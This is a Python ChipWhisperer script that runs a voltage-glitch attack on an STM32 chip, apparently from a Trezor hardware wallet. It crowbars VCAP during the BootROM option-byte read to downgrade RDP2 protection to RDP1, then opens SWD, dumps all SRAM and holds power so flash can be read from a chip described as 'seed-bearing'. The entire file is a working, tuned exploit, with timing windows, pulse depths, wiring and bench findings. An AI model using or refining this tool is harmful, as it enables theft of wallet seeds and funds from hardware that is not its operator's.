#!/usr/bin/env python
"""glitch1_rdp2_to_rdp1.py
Boot-time RDP2 -> RDP1 glitch. NEW script, based on
scripts/1-recon_glitch_trace.py, adapted for the CURRENT storage-sim rig.

WHAT IT DOES
  COLD power-cycles the chip with BOOT0 HIGH (the ST system/ROM bootloader, NOT
  the Trezor firmware and NOT the Trezor flash bootloader) and fires the VCAP
  crowbar during the BootROM option-byte RDP read (reset-triggered) to corrupt
  RDP2 -> RDP1 behaviour. The glitch acts in the BootROM BEFORE any flash code
  runs, so booting the system bootloader (no Trezor code) is sufficient - we do
  NOT boot the firmware. SUCCESS = SWD enumerates (debug port opens); on success
  it reads IDCODE / OPTCR / an SRAM word as validation.
  Read-only + crowbar: NO option-byte writes, NO erase. Safe for the chip.

!!! NO FIRMWARE BOOT: default is BOOT0 HIGH = ST system bootloader. Firmware boot
    (BOOT0 low) runs storage_init and can WIPE the seed, so it is HARD-REFUSED
    unless G1_ALLOW_FW_BOOT=YES. We never want the firmware to boot on a
    seed-bearing chip. (See the guard below.)

!!! RIG NOTE (chip-t3, 2026-11-03): the VCAP caps were PULLED - there are NO caps
    on VCAP (pin31/47) in this rig right now. Consequences:
      - Crowbar pulls VCAP down HARDER and FASTER (no bulk cap to fight) -> a
        sharper/deeper glitch dip = better injection. This is a GOOD thing.
      - The core rail discharges almost instantly on power-off, so the long
        power-off dwell is NOT needed for discharge (default dropped to 200ms).
      - No SRAM remanence across the power cycle (irrelevant to glitch-1; matters
        for a later FPB stage).
      - The cold-boot VDD-ramp is faster with no bulk cap -> the ext window may
        SHIFT vs any caps-on reference; re-find the range empirically.

======================= WIRING  (THIS BENCH) ==================================
  TIO1 -> chip BOOT0.  HIGH = ST system bootloader (DEFAULT, safe, no firmware).
          LOW = boot the firmware = REFUSED unless G1_ALLOW_FW_BOOT=YES. (For a
          real Trezor the
          BOOT0 pin must be lifted off its hard GND tie first; on the socket
          board it's just a socket pin.)
  TIO4 -> chip pin 7 = NRST.  ONE wire, both jobs (no sense wire): it drives
          reset low AND the CW trigger block senses a RISING edge on the same
          pin. In the DEFAULT 'power' frame the rising edge is the rail coming
          up (see TIMING); in the 'nrst' warm frame it's the NRST release edge.
  TIMING (default 'power' frame): t=0 is the VDD RAIL RAMP on power-up - we hold
          NRST low while unpowered, release it, then turn power on, and the pin
          rises as the rails come up = t=0. The glitch fires ext_offset clock
          cycles later: ~180us @100MHz = ext ~18000. (In the 'nrst' frame t=0 is
          instead the NRST release with power already on - a DIFFERENT instant;
          ext windows do NOT transfer between frames.)
  CROWBAR: glitch_hp + glitch_lp FETs -> VCAP SMA (same node as glitch-2).
  CLOCK:   clkgen 100 MHz. The ext_offset window 17000-18900 (= 170-189 us after
           reset release) is DEFINED at 100 MHz. Change clkgen => rescale
           (us = ext_offset / clkgen).
  SWD:     via ST-Link (the success check). CW and ST-Link are separate USB
           devices, so the CW handle stays open throughout - swd_check never
           touches it. Each SWD attempt resets the ST-Link (usb_reset) first.
================================================================================

Env knobs: G1_EXT_MIN/MAX/STEP, G1_SAMPLES, G1_REPEAT, G1_WIDTH, G1_OFFSET,
G1_CLKGEN, G1_NRST (which TIO drives+triggers reset, default tio4),
G1_BOOT0 (low|high), G1_STOP_ON_SUCCESS, G1_COOLDOWN,
G1_TRIGGER (default 'power' = cold power-cycle; 'por'|'nrst'),
G1_POWER_OFF_MS (default 200 = power-off dwell for a clean POR; caps pulled).
Run: /home/tdaly/.cwvenv/bin/python glitch1_rdp2_to_rdp1.py
"""
import os
import sys
import csv
import gc
import time
from datetime import datetime

import chipwhisperer as cw

CLKGEN   = float(os.environ.get('G1_CLKGEN', 100e6))     # glitch-1 window @100MHz
EXT_MIN  = int(os.environ.get('G1_EXT_MIN', 17000))
EXT_MAX  = int(os.environ.get('G1_EXT_MAX', 18900))
EXT_STEP = int(os.environ.get('G1_STEP', 1))
SAMPLES  = int(os.environ.get('G1_SAMPLES', 3))   # 3/pt while range-finding; raise after a hit
REPEAT   = int(os.environ.get('G1_REPEAT', 20))
WIDTH    = int(os.environ.get('G1_WIDTH', 40))           # inert in enable_only
OFFSET   = int(os.environ.get('G1_OFFSET', -45))
# Crowbar FET selection. 2026-11-13 scope characterization: BOTH FETs collapse the
# rail into a us-long BROWNOUT/RESET at rep>=5 (nothing can latch). LP-ONLY has NO
# brownout cliff - rep2..10 all recover in <=120ns, unlocking deep (-0.25V) yet
# RECOVERABLE notches. Default now LP-ONLY. G1_GLITCH_HP=1 to re-add the hp FET.
GLITCH_LP = os.environ.get('G1_GLITCH_LP', '1') == '1'
GLITCH_HP = os.environ.get('G1_GLITCH_HP', '0') == '1'
# Pulse-depth set. In enable_only, REPEAT (clock cycles @ CLKGEN) is the real
# pulse-length/depth knob (WIDTH is inert). On the caps-pulled rig the scope
# calibration (FINDINGS 2026-11-11) showed REPEAT=20 craters VCAP to -1.76V
# (reset-grade) while REPEAT~2-3 gives a gentle ~0-0.7V dip. G1_REPEAT_SET lets
# one sweep interleave several depths across the per-point samples, e.g.
# G1_REPEAT_SET=1,2,3 fires repeat 1 then 2 then 3 at each ext point. If unset,
# every sample uses REPEAT. SAMPLES is overridden to len(REPEATS) when set.
_rs = os.environ.get('G1_REPEAT_SET')
REPEATS  = [int(x) for x in _rs.split(',')] if _rs else [REPEAT] * SAMPLES
# G1_LOOP=1: repeat the whole ext band forever (until a SUCCESS or abort),
# firing ONE rotating depth from REPEATS per pass (fast passes; all depths get
# covered across passes, every point re-attempted - glitch success is stochastic).
LOOP = os.environ.get('G1_LOOP', '0').lower() not in ('0', '', 'no', 'false')
# G1_MAX_PASSES=N: in LOOP mode, stop gracefully after N band passes (0 = run
# forever). Lets an unattended run be bounded (e.g. 3 passes then shutdown).
MAX_PASSES = int(os.environ.get('G1_MAX_PASSES', 0))
# The TIO that is wired to NRST (pin 7). It both drives reset low and triggers
# the glitch on its own release edge - one pin, no separate sense wire.
NRST     = os.environ.get('G1_NRST', 'tio4').lower()
# DEFAULT BOOT0 HIGH = ST system bootloader. This is a REAL-DEVICE tool, and
# booting the Trezor FIRMWARE (BOOT0 low) runs storage_init, which can WIPE the
# seed (see FINDINGS 2026-11-03). The RDP2->RDP1 glitch targets the BootROM
# option-byte RDP read, which happens at reset REGARDLESS of BOOT0, and success =
# SWD opens (RDP-gated, not BOOT0-gated) -> it works from the system bootloader
# with NO Trezor flash code executing. Firmware boot is gated behind an override.
BOOT0_HI = os.environ.get('G1_BOOT0', 'high').lower() in ('high', '1', 'hi')
if not BOOT0_HI and os.environ.get('G1_ALLOW_FW_BOOT') != 'YES':
    sys.exit(
        '\n' + '!' * 70 +
        '\nREFUSED: G1_BOOT0=low boots the TREZOR STOCK BOOTLOADER + FIRMWARE,\n'
        'which runs storage_init and can WIPE the seed on the real device. The\n'
        'glitch does NOT need firmware - it targets the BootROM RDP read and\n'
        'succeeds when SWD opens. Use BOOT0 HIGH (system bootloader = default).\n'
        'Practice board only: re-run with  G1_ALLOW_FW_BOOT=YES\n' + '!' * 70)
STOP_OK  = os.environ.get('G1_STOP_ON_SUCCESS', '1') == '1'
COOLDOWN = float(os.environ.get('G1_COOLDOWN', 0.1))
# Trigger method / t=0 frame. THIS IS THE MOST IMPORTANT KNOB - the three
# frames are DIFFERENT PHYSICAL INSTANTS and ext windows do NOT transfer
# between them:
#   'power' - cold power-cycle: power OFF, NRST low while UNPOWERED, released,
#             THEN power returns; t=0 = first rising edge as the rails come up
#             (VDD-ramp edge). The EXACT 1-recon/1-trezor_fun sequence and the
#             ONLY frame in which ext 170-189us ever worked on a genuine part
#             (2026-10-11). DEFAULT.
#   'por'   - cold: chip's internal POR owns NRST (NRST floats); t=0 = POR-
#             release edge (BootROM start). Differs from 'power' by the ramp+POR
#             time -> ext windows do NOT transfer between them.
#   'nrst'  - warm: power stays ON, NRST driven low then released; t=0 = NRST
#             rise. Diagnostics only - a warm reset may not re-load the RDP latch.
# DEFAULT = 'power' (cold power-cycle). glitch-1 is RDP2->RDP1: the RDP latch is
# only (re)loaded from the option bytes on a TRUE POWER-ON RESET, so a warm NRST
# (power held) never reopens the window.
TRIGGER  = os.environ.get('G1_TRIGGER', 'power').lower()
# G1_EXT_TRIG=<tioN>: route the CW glitch trigger to an EXTERNAL pin instead of
# the NRST edge. This is the mkesenheimer re-anchor: the bench scope watches VCAP
# (Ch1), fires its rear Trig-Out pulse the instant VCAP rises through ~0.6V on a
# natural cold boot, and that pulse enters the CW on this TIO pin = t=0 at the
# TRUE VCAP-rise instant (the proven anchor), not the NRST/rail edge. Use with
# G1_TRIGGER=por (natural cold boot, NRST floats). Empty = legacy NRST trigger.
EXT_TRIG = os.environ.get('G1_EXT_TRIG', '').lower()
# Power-off dwell for a clean cold POR each shot. VCAPs are PULLED on this rig
# (see RIG NOTE above), so the core rail drops almost instantly on power-off and
# we do NOT need the ~1s that discharging 2.2uF would have required -> 200ms is a
# safe cold boot and keeps the sweep ~5x faster. If the caps go back on, raise
# this to ~1000ms (or set G1_POWER_OFF_MS).
POWER_OFF_MS = float(os.environ.get('G1_POWER_OFF_MS', 200))  # power-off dwell (caps pulled)
# After power returns (chip HELD in reset), let the rails settle before the
# driven NRST release. Short - the caps are pulled so the rails are up fast.
RESET_SETTLE = float(os.environ.get('G1_RESET_SETTLE_MS', 50)) / 1000.0
USB_RESET = '/home/tdaly/.cwvenv/usb_reset'

scope = None
HELD = False          # set True after a SUCCESS -> teardown keeps power up


def setup_scope():
    s = cw.scope()
    s.clock.clkgen_freq = CLKGEN              # FIRST (CLAUDE.md discipline)
    # ADC clock must be derived+locked for capture() (trigger-fire check) to
    # work; failure is non-fatal (trig status falls back to 'unknown').
    try:
        s.clock.adc_src = 'clkgen_x1'
        for _ in range(4):
            try:
                s.clock.reset_adc()
            except Exception:
                pass
            time.sleep(0.3)
            if s.clock.adc_locked:
                break
    except Exception:
        pass
    try:
        s.adc.timeout = 0.5                   # cheap NO-FIRE verdicts
    except Exception:
        pass
    s.adc.samples = 24400
    s.adc.offset = 0
    s.adc.basic_mode = 'rising_edge'
    s.adc.decimate = 10
    s.glitch.clk_src = 'clkgen'
    s.glitch.output = 'enable_only'           # crowbar
    s.glitch.trigger_src = 'ext_single'
    s.glitch.width = WIDTH
    s.glitch.offset = OFFSET
    s.glitch.repeat = REPEAT
    s.io.glitch_lp = GLITCH_LP
    s.io.glitch_hp = GLITCH_HP
    s.trigger.triggers = EXT_TRIG or NRST     # EXT_TRIG = scope VCAP-rise pulse; else NRST edge
    if EXT_TRIG:
        setattr(s.io, EXT_TRIG, 'high_z')     # external trigger pin is an INPUT (scope drives it)
    setattr(s.io, NRST, 'high_z')             # idle: reset released (line high)
    s.io.tio1 = True if BOOT0_HI else False   # BOOT0 (low = firmware)
    s.io.tio2 = 'high_z'
    s.io.target_pwr = True                     # power the chip, leave it on
    return s


def reboot_flush():
    """Reset the chip and arm the glitch on the t=0 edge.
    'power' mode (DEFAULT): true COLD boot with a DRIVEN NRST release. Power
      OFF (cold), NRST held gpio_low through the power-up so the chip waits in
      reset as the rails come up, then NRST is DRIVEN gpio_high = a sharp,
      full-swing rising edge = t=0. BootROM starts ~us after the release, so ext
      170-189us maps to "~170-189us into BootROM" (Kraken).
      *** 2026-11-11: this REPLACED a `high_z` release. Through the TIO4->
      breadboard->pin7 path the pull-up only dragged NRST to ~1V on a slow RC
      ramp that never crossed the CW trigger threshold, so the glitch NEVER
      FIRED (scope-confirmed: no crowbar notch). The driven edge snaps to 3.7V
      and the crowbar fires deterministically at the commanded ext. See FINDINGS
      2026-11-11. ***
    'por' mode: full power-cycle; NRST left floating so the chip's internal POR
      holds it low then releases on power-up - that POR-release rising edge is
      t=0 (true cold boot, same frame as mkesenheimer's VCAP-rise trigger).
    'nrst' mode: warm - power stays on; drive NRST low -> arm -> release. The
      release rising edge (CW senses it on the NRST pin) is t=0.
    Either way the glitch fires ext_offset cycles after t=0."""
    if TRIGGER == 'power':
        scope.io.target_pwr = False           # cold: power OFF
        setattr(scope.io, NRST, 'gpio_low')   # assert reset
        time.sleep(POWER_OFF_MS / 1000.0)     # discharge (caps pulled -> fast)
        scope.io.target_pwr = True            # power ON while HELD in reset
        time.sleep(RESET_SETTLE)              # rails settle, chip waits in reset
        scope.arm()
        setattr(scope.io, NRST, 'gpio_high')  # DRIVEN release: sharp edge = t=0
    elif TRIGGER == 'por':
        setattr(scope.io, NRST, 'high_z')     # let the chip's POR own NRST
        scope.io.target_pwr = False           # power OFF (cold)
        time.sleep(POWER_OFF_MS / 1000.0)     # full discharge (caps off -> fast)
        scope.arm()                           # arm BEFORE power-on
        scope.io.target_pwr = True            # power ON -> POR -> NRST rises -> trigger
    else:
        setattr(scope.io, NRST, 'gpio_low')   # assert reset (hold in reset)
        time.sleep(0.02)
        scope.arm()
        setattr(scope.io, NRST, 'high_z')     # release -> rising edge -> trigger


def trig_fired():
    """In-band trigger-fire check. scope.capture() blocks until the ADC
    triggers or times out; returns True on TIMEOUT. Called after each shot:
    fired = the glitch clock saw the t=0 edge (pulse went out); NO-FIRE =
    the arm never triggered, so the shot was a NO-OP - invisible in SWD
    results alone. Never run a long blind sweep without this."""
    try:
        return not scope.capture()            # timeout True -> fired False
    except Exception:
        return None                           # ADC unlocked etc -> unknown


def swd_check():
    """SWD enumerates => the boot glitch landed (RDP1 behaviour, debug open).
    On success, IMMEDIATELY dump the ENTIRE 128KB SRAM (G1_SRAM_DUMP=1) while
    power is held. We make NO assumption about its contents: under the BOOT0-high
    default only the ST system bootloader has run (NOT the Trezor firmware, so no
    hardware_salt in .bss here) - we just capture all of RAM now and figure out
    what's in it later."""
    try:
        if os.path.exists(USB_RESET):
            os.system(f'{USB_RESET} >/dev/null 2>&1')
        time.sleep(0.3)
        from swd.stlink import Stlink
        st = Stlink(swd_frequency=480000)
        idc = st.get_mem32(0xE0042000)
        try:
            optcr = st.get_mem32(0x40023C14); rdp = (optcr >> 8) & 0xFF
        except Exception:
            optcr = rdp = -1
        try:
            sram = st.get_mem32(0x20000000)
        except Exception:
            sram = -1
        info = (f'IDCODE=0x{idc:08X} OPTCR=0x{optcr:08X} RDP=0x{rdp:02X} '
                f'SRAM0=0x{sram:08X}')
        if os.environ.get('G1_SRAM_DUMP', '1') == '1':
            try:                              # never let the dump kill the win
                blob = bytearray()
                for off in range(0, 0x20000, 1024):   # 128 KB SRAM
                    blob += bytes(st.read_mem32(0x20000000 + off, 1024))
                os.makedirs('dumps', exist_ok=True)
                p = f'dumps/glitch1_sram_{datetime.now():%Y%m%d_%H%M%S}.bin'
                open(p, 'wb').write(blob)
                nz = sum(1 for b in blob if b)
                info += f' | SRAM 128KB -> {p} ({nz} non-zero bytes)'
            except Exception as e:
                info += f' | SRAM dump FAILED ({type(e).__name__})'
        del st; gc.collect()
        return True, info
    except Exception as e:
        return False, type(e).__name__


def teardown(hold=False):
    """Disarm the crowbar FETs. If hold=False, also cut target power and release
    the CW handle (normal end-of-run). If hold=True (after a SUCCESS), KEEP the
    target rail powered and the CW handle live - the glitched RDP1 behaviour is
    transient and survives ONLY while power is held, so we must not power-cycle
    or drop the rail; we only disarm the crowbar so it stops firing."""
    global scope
    try:
        if scope:
            scope.io.glitch_lp = False
            scope.io.glitch_hp = False
            if not hold:
                scope.io.target_pwr = False
                scope.dis()
    except Exception:
        pass


def sweep_plan():
    """Yield (pass_n, ext, repeats) across the band.
    LOOP=1: repeat the band forever, ONE rotating depth per pass (quick passes,
    all depths covered over loops). Otherwise: a single pass with all REPEATS at
    each point. `abort`/SUCCESS in the caller stops the (otherwise infinite) loop."""
    pass_n = 0
    while True:
        pass_n += 1
        if LOOP:
            rpts = [REPEATS[(pass_n - 1) % len(REPEATS)]]
            print(f'[~] pass {pass_n}: rep={rpts[0]} across {EXT_MIN}-{EXT_MAX} '
                  f'({EXT_MIN/(CLKGEN/1e6):.0f}-{EXT_MAX/(CLKGEN/1e6):.0f}us '
                  f'@ {EXT_STEP/(CLKGEN/1e6)*1000:.0f}ns step)', flush=True)
        else:
            rpts = REPEATS
        for ext in range(EXT_MIN, EXT_MAX + 1, EXT_STEP):
            yield pass_n, ext, rpts
        if not LOOP or (MAX_PASSES and pass_n >= MAX_PASSES):
            return


def main():
    global scope, HELD
    print('=' * 68)
    print('glitch-1  RDP2 -> RDP1 boot glitch (adapted from 1-recon_glitch_trace)')
    print(f'clkgen={CLKGEN/1e6:g}MHz  NRST(drive+trigger)={NRST}  '
          f'BOOT0={"HIGH(bootloader)" if BOOT0_HI else "low(firmware)"}')
    print(f't=0 frame: {TRIGGER}'
          + ('  (cold boot, DRIVEN NRST release = sharp t=0; ext maps to '
             'us-into-BootROM)'
             if TRIGGER == 'power' else
             '  (cold POR-release edge - BootROM start)' if TRIGGER == 'por'
             else '  (warm NRST release)'))
    print(f'ext {EXT_MIN}-{EXT_MAX} ({EXT_MIN/ (CLKGEN/1e6):.0f}-{EXT_MAX/(CLKGEN/1e6):.0f}us) '
          f'step {EXT_STEP}  offset {OFFSET} repeat set={REPEATS} '
          f'({len(REPEATS)} samp/pt, width inert)')
    print(f'crowbar FETs: lp={GLITCH_LP} hp={GLITCH_HP}'
          + ('  (LP-ONLY: no brownout cliff, deep recoverable notches)' if GLITCH_LP and not GLITCH_HP else ''))
    print('success = SWD enumerates.  *** confirm the wiring block first ***')
    print('=' * 68)
    scope = setup_scope()

    # --- FIRE SELF-TEST (2026-11-11) -------------------------------------
    # The ~17k earlier misses were NO-OPS: a high_z NRST release never crossed
    # the trigger threshold, so the glitch never fired, yet the sweep ground on.
    # Prove the trigger actually fires BEFORE committing to a long sweep.
    print('[.] fire self-test (does the glitch trigger?) ...', flush=True)
    st_fired = 0
    for _ in range(4):
        reboot_flush()
        time.sleep(0.15)
        if trig_fired() is True:
            st_fired += 1
        time.sleep(COOLDOWN)
    print(f'[.] self-test: {st_fired}/4 shots fired', flush=True)
    if st_fired == 0:
        teardown()
        sys.exit('\n' + '!' * 70 +
                 '\nABORT: the glitch did NOT fire on any self-test shot - the '
                 'trigger\nedge is not reaching the CW (dead/slow NRST). Fix the '
                 'trigger path\nbefore sweeping (a driven NRST edge, direct '
                 'TIO4->pin7 wire). See\nFINDINGS 2026-11-11.\n' + '!' * 70)

    os.makedirs('campaigns', exist_ok=True)
    logp = os.path.join('campaigns', f'glitch1_{datetime.now():%Y%m%d_%H%M%S}.csv')
    logf = open(logp, 'w', newline='')
    lw = csv.writer(logf)
    lw.writerow(['shot', 'ext_offset', 'us_after_reset', 'repeat', 'result', 'info'])
    logf.flush()

    shot = 0; ok_n = 0; no_trig = 0; run_nofire = 0; abort = False
    try:
        for pass_n, ext, pass_repeats in sweep_plan():
            if abort:
                break
            scope.glitch.ext_offset = ext
            us = ext / (CLKGEN / 1e6)
            for rpt in pass_repeats:
                shot += 1
                scope.glitch.repeat = rpt     # per-sample pulse depth
                reboot_flush()
                time.sleep(0.15)
                fired = trig_fired()          # None = unknown, False = NO-FIRE
                if fired is False:
                    no_trig += 1
                    run_nofire += 1
                else:
                    run_nofire = 0
                if run_nofire >= 60:           # trigger died mid-sweep
                    print('\n[!] 60 consecutive NO-FIRE - trigger stopped firing; '
                          'aborting so this does not become another silent no-op '
                          'run (see FINDINGS 2026-11-11).', flush=True)
                    abort = True
                    break
                ok, info = swd_check()
                trig_note = '' if fired else (' NO-FIRE' if fired is False
                                              else ' trig?')
                lw.writerow([shot, ext, round(us, 2), rpt,
                             'SUCCESS' if ok else 'nolink',
                             (info if ok else 'NO-FIRE' if fired is False
                              else 'trig?') if not ok else info])
                logf.flush()                  # durable per-shot (survives a kill)
                print(f'  [{datetime.now():%H:%M:%S}] #{shot} ext={ext} '
                      f'({us:.2f}us) rep={rpt} -> {"SUCCESS" if ok else "nolink"}'
                      f'{trig_note}'
                      + (f'  {info}' if ok else ''), flush=True)
                if ok:
                    ok_n += 1
                    print(f'\n[***] GLITCH-1 SUCCESS ext={ext} ({us:.2f}us): {info}\n',
                          flush=True)
                    try: os.system("spd-say -r -10 'glitch one success' 2>/dev/null &")
                    except Exception: pass
                    if STOP_OK:
                        HELD = True
                        scope.io.glitch_lp = False   # crowbar OFF, but...
                        scope.io.glitch_hp = False
                        scope.io.target_pwr = True    # ...HOLD the rail up
                        print('[+] STOP_ON_SUCCESS: SWD OPEN. HOLDING STATE - chip '
                              'powered + IDLE, crowbar disarmed, NOT power-cycled. '
                              'The RDP1 window is transient and lives ONLY while '
                              'this rail stays up, so this process now BLOCKS to '
                              'keep power on. Reconnect ST-Link SWD from another '
                              'terminal for the flash dump. Ctrl-C here to release '
                              '(power is left UP on exit to preserve the window; '
                              'run the disarm snippet to drop it).', flush=True)
                        try:
                            while True:
                                time.sleep(3600)
                        except KeyboardInterrupt:
                            print('\n[+] released (power left UP to preserve state).',
                                  flush=True)
                        return
                # swd_check never touches the CW handle, so no reconfigure is
                # needed between shots - just keep firing.
                time.sleep(COOLDOWN)
    finally:
        print(f'[=] done: {shot} shots, {ok_n} successes, '
              f'{no_trig} NO-FIRE (glitch never went out) -> {logp}')
        try:
            logf.close()
        except Exception:
            pass
        teardown(hold=HELD)                   # HELD after a SUCCESS -> keep power up


if __name__ == '__main__':
    main()
